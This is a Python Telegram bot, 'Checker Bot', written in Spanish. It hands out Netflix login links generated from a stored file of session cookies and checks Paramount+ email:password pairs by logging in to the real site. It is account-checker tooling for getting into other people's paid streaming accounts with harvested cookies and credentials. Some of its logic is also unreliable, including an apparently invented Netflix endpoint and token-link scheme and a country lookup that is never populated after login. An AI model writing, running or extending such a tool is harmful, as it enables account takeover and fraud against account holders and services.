import os
import re
import random
import requests
from bs4 import BeautifulSoup
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ApplicationBuilder, CommandHandler, CallbackQueryHandler, MessageHandler, filters, ContextTypes
from telegram.constants import ParseMode

# Configuración
BOT_TOKEN = os.getenv('BOT_TOKEN')
if not BOT_TOKEN:
    raise ValueError("No se encontró la variable de entorno BOT_TOKEN")

# Variables globales para manejar el estado de espera
user_waiting_for_cookie = {}
user_waiting_for_paramount = {}

def get_random_cookie_from_file(filename):
    """Lee una cookie aleatoria de un archivo"""
    try:
        with open(filename, 'r', encoding='utf-8') as f:
            cookies = [line.strip() for line in f if line.strip()]
            if cookies:
                return random.choice(cookies)
    except FileNotFoundError:
        pass
    return None

def parse_netflix_cookie(cookie):
    """Parsea una cookie de Netflix y extrae información relevante"""
    result = {
        "status": False,
        "name": "",
        "plan": "",
        "profiles": 0,
        "country": "",
        "email": "",
        "links": {"phone": "", "pc": "", "tv": ""}
    }
    
    try:
        # Usar requests en lugar de selenium para mayor eficiencia
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"
        }
        
        # Intentar obtener información del perfil
        session = requests.Session()
        session.headers.update(headers)
        
        # Endpoint para obtener información del perfil
        profile_url = "https://www.netflix.com/api/sherlock/manifest"
        response = session.get(profile_url, cookies={"profileIds": cookie})
        
        if response.status_code == 200:
            data = response.json()
            if "members" in data and len(data["members"]) > 0:
                member = data["members"][0]
                result["status"] = True
                result["name"] = member.get("displayName", "N/A")
                result["plan"] = member.get("currentSubscriptionType", "N/A")
                result["profiles"] = len(member.get("profiles", []))
                result["country"] = member.get("billingCountry", "N/A")
                
                # Generar NFTokens
                base_token = cookie.split(';')[0].split('=')[1] if '=' in cookie else cookie
                result["links"]["phone"] = f"https://www.netflix.com/login?next=&profileId={base_token}&source=mobile&uflp=true"
                result["links"]["pc"] = f"https://www.netflix.com/login?next=&profileId={base_token}"
                result["links"]["tv"] = f"https://www.netflix.com/login?next=&profileId={base_token}&uflp=true"
                
    except Exception as e:
        print(f"Error parsing cookie: {e}")
    
    return result

async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [
        [InlineKeyboardButton("🔒 Acceso gratuito", callback_data="free_access")],
        [InlineKeyboardButton("📃 Cuenta gratuita", callback_data="free_account")],
        [InlineKeyboardButton("🔎 Comprobar Cookies Personales", callback_data="check_personal")],
        [InlineKeyboardButton("🛒 Soporte", url="https://t.me/AXELMOLINA123345")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        "╔══════════════════════════════╗\n"
        "║   🎬  C H E C K E R  B O T  🎬 ║\n"
        "╚══════════════════════════════╝\n\n"
        "Comandos disponibles:\n\n"
        "• /nft — Generación de tokens para Netflix\n"
        "• /nftv+codigo — 🍿 Para conectar Tú Tv\n\n"
        "NOTA: USALO CON RESPONSABILIDAD, NO HACER MAL USO.\n\n"
        "Bot by: @AXELMOLINA123345",
        reply_markup=reply_markup
    )

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    user_id = query.from_user.id
    
    if query.data == "free_access":
        keyboard = [
            [InlineKeyboardButton("📱Inicio de sesión en Netflix por teléfono", callback_data="netflix_phone")],
            [InlineKeyboardButton("🖥Inicio de sesión en Netflix por PC", callback_data="netflix_pc")],
            [InlineKeyboardButton("📺Inicio de sesión en Netflix por TV", callback_data="netflix_tv")],
            [InlineKeyboardButton("⬅️Regresar", callback_data="back_to_main")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "╔══════════════════════════╗\n"
            "║   🔒 ACCESO GRATUITO     ║\n"
            "╚══════════════════════════╝\n\n"
            "Elige uno 👇",
            reply_markup=reply_markup
        )
    
    elif query.data == "free_account":
        keyboard = [
            [InlineKeyboardButton("🔵Paramount+", callback_data="paramount_plus")],
            [InlineKeyboardButton("⬅️Regresar", callback_data="back_to_main")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "╔══════════════════════════╗\n"
            "║   📃 CUENTA GRATUITA     ║\n"
            "╚══════════════════════════╝\n\n"
            "Elige un servicio 👇",
            reply_markup=reply_markup
        )
    
    elif query.data == "check_personal":
        user_waiting_for_cookie[user_id] = True
        
        await query.edit_message_text(
            "╔══════════════════════════╗\n"
            "║   🔎 COMPROBADOR COOKIES PERSONALES ║\n"
            "╚══════════════════════════╝\n\n"
            "ENVIAME TÚ COOKIE DE NETFLIX PARA COMPROBAR TÚ CUENTA Y DARTE ACCESO A TÚ CUENTA\n\n"
            "NOTA: 🚫NO ME HAGO RESPONDABLE DEL MAL USO\n\n"
            "DARÉ NFTOKEN: 📱PHONE, 🖥PC, 📺TV, YA LISTOS PARA USARSE 😎",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("⬅️Regresar", callback_data="back_to_main")]
            ])
        )
    
    elif query.data.startswith("netflix_"):
        device = query.data.replace("netflix_", "")
        cookie = get_random_cookie_from_file("internal_cookies.txt")
        
        if cookie:
            result = parse_netflix_cookie(cookie)
            
            if result["status"]:
                message = f"✅ Cookie Interna Válida (Respalco)\n\n"
                message += f"Detalles de la cuenta:\n"
                message += f"• Nombre: {result['name']}\n"
                message += f"• Plan: {result['plan']}\n"
                message += f"• Perfiles: {result['profiles']}\n"
                message += f"• País: {result['country']}\n"
                message += f"• Correo: {result['email']}\n\n"
                message += f"Enlace de acceso:\n\n"
                
                if device == "phone":
                    message += f"📱 Phone: {result['links']['phone']}\n"
                elif device == "pc":
                    message += f"💻 PC: {result['links']['pc']}\n"
                elif device == "tv":
                    message += f"📺 TV: {result['links']['tv']}\n"
                
                message += "\n🍿QUÉ LO DISFRUTES MUCHO! 😎"
                
                await query.edit_message_text(message)
            else:
                await query.edit_message_text("❌ No se pudo verificar la cookie interna.")
        else:
            await query.edit_message_text("❌ No hay cookies disponibles en internal_cookies.txt")
    
    elif query.data == "paramount_plus":
        user_waiting_for_paramount[user_id] = True
        await query.edit_message_text(
            "Envíame las credenciales en formato: correo:contraseña",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("⬅️Regresar", callback_data="back_to_main")]
            ])
        )
    
    elif query.data == "back_to_main":
        keyboard = [
            [InlineKeyboardButton("🔒 Acceso gratuito", callback_data="free_access")],
            [InlineKeyboardButton("📃 Cuenta gratuita", callback_data="free_account")],
            [InlineKeyboardButton("🔎 Comprobar Cookies Personales", callback_data="check_personal")],
            [InlineKeyboardButton("🛒 Soporte", url="https://t.me/AXELMOLINA123345")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "╔══════════════════════════════╗\n"
            "║   🎬  C H E C K E R  B O T  🎬 ║\n"
            "╚══════════════════════════════╝\n\n"
            "Comandos disponibles:\n\n"
            "• /nft — Generación de tokens para Netflix\n"
            "• /nftv+codigo — 🍿 Para conectar Tú Tv\n\n"
            "NOTA: USALO CON RESPONSABILIDAD, NO HACER MAL USO.\n\n"
            "Bot by: @AXELMOLINA123345",
            reply_markup=reply_markup
        )

async def message_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    # Manejar cookies personales
    if user_id in user_waiting_for_cookie:
        cookie = update.message.text.strip()
        result = parse_netflix_cookie(cookie)
        
        if result["status"]:
            msg = f"""✅ Cookie Válida

Detalles:
• Nombre: {result['name']}
• Plan: {result['plan']}
• Países: {result['country']}
• Perfiles: {result['profiles']}
• Correo: {result.get('email', 'N/A')}

🔗 Enlaces con NFTOKEN generados:

📱 Phone: {result['links'].get('phone', 'No disponible')}
💻 PC: {result['links'].get('pc', 'No disponible')}
📺 TV: {result['links'].get('tv', 'No disponible')}

⚠️ NOTA: USALO CON RESPONSABILIDAD, NO HACER MAL USO."""
            
            await update.message.reply_text(msg, parse_mode='HTML')
        else:
            await update.message.reply_text("❌ Cookie inválida o no se pudo verificar.")
        
        del user_waiting_for_cookie[user_id]
    
    # Manejar cuentas de Paramount+
    elif user_id in user_waiting_for_paramount:
        text = update.message.text.strip()
        parts = text.split(':', 1)
        
        if len(parts) == 2:
            email, password = parts[0].strip(), parts[1].strip()
            
            # Verificar cuenta de Paramount+
            result = verify_paramount_account(email, password)
            
            if result["status"]:
                msg = f"""╔══════════════════════════╗
║ 🔵 P A R A M O U N T G R A T I S ║
╚══════════════════════════╝

Correo: {email}:{password}
País = {result['country']}
Activa = Sí
Plan = Suscripción de socio (estándar)
Tipo de plan = estándar
Vencimiento = N/A
Configurado por = @AXEL

⚠️ Nota: Utiliza una VPN del mismo país que la cuenta.

✅ Verificada como activa"""
                
                await update.message.reply_text(msg, parse_mode='HTML')
            else:
                await update.message.reply_text(f"❌ Cuenta inválida: {result.get('error', 'Error desconocido')}")
        
        else:
            await update.message.reply_text("Formato incorrecto. Debe ser: correo:contraseña")
        
        del user_waiting_for_paramount[user_id]

def verify_paramount_account(email, password):
    """Verifica si una cuenta de Paramount+ es válida usando requests y BeautifulSoup"""
    result = {
        "status": False,
        "country": "",
        "error": ""
    }
    
    try:
        session = requests.Session()
        session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"
        })
        
        # Obtener la página de login
        login_page = session.get("https://www.paramountplus.com/account/login/")
        soup = BeautifulSoup(login_page.content, 'html.parser')
        
        # Buscar el token CSRF si existe
        csrf_token = ""
        csrf_input = soup.find('input', {'name': 'csrf_token'})
        if csrf_input:
            csrf_token = csrf_input.get('value', '')
        
        # Datos para el formulario de login
        login_data = {
            "email": email,
            "password": password,
            "csrf_token": csrf_token
        }
        
        # Enviar el formulario de login
        login_response = session.post(
            "https://www.paramountplus.com/account/login/",
            data=login_data,
            headers={
                "Referer": "https://www.paramountplus.com/account/login/"
            }
        )
        
        # Verificar si la redirección fue exitosa
        if login_response.status_code == 200 and "account" in login_response.url.lower():
            # Extraer información del país si está disponible
            country = "US"  # Default
            
            # Intentar encontrar información del país en la página
            country_meta = soup.find('meta', {'name': 'geo.country'})
            if country_meta:
                country = country_meta.get('content', 'Unknown')
            
            result["status"] = True
            result["country"] = country
            
        else:
            result["error"] = "Credenciales incorrectas o cuenta expirada"
            
    except Exception as e:
        result["error"] = str(e)
    
    return result

def main():
    application = ApplicationBuilder().token(BOT_TOKEN).build()
    
    # Handlers
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CallbackQueryHandler(button_handler))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, message_handler))
    
    print("Bot iniciado...")
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == '__main__':
    main()
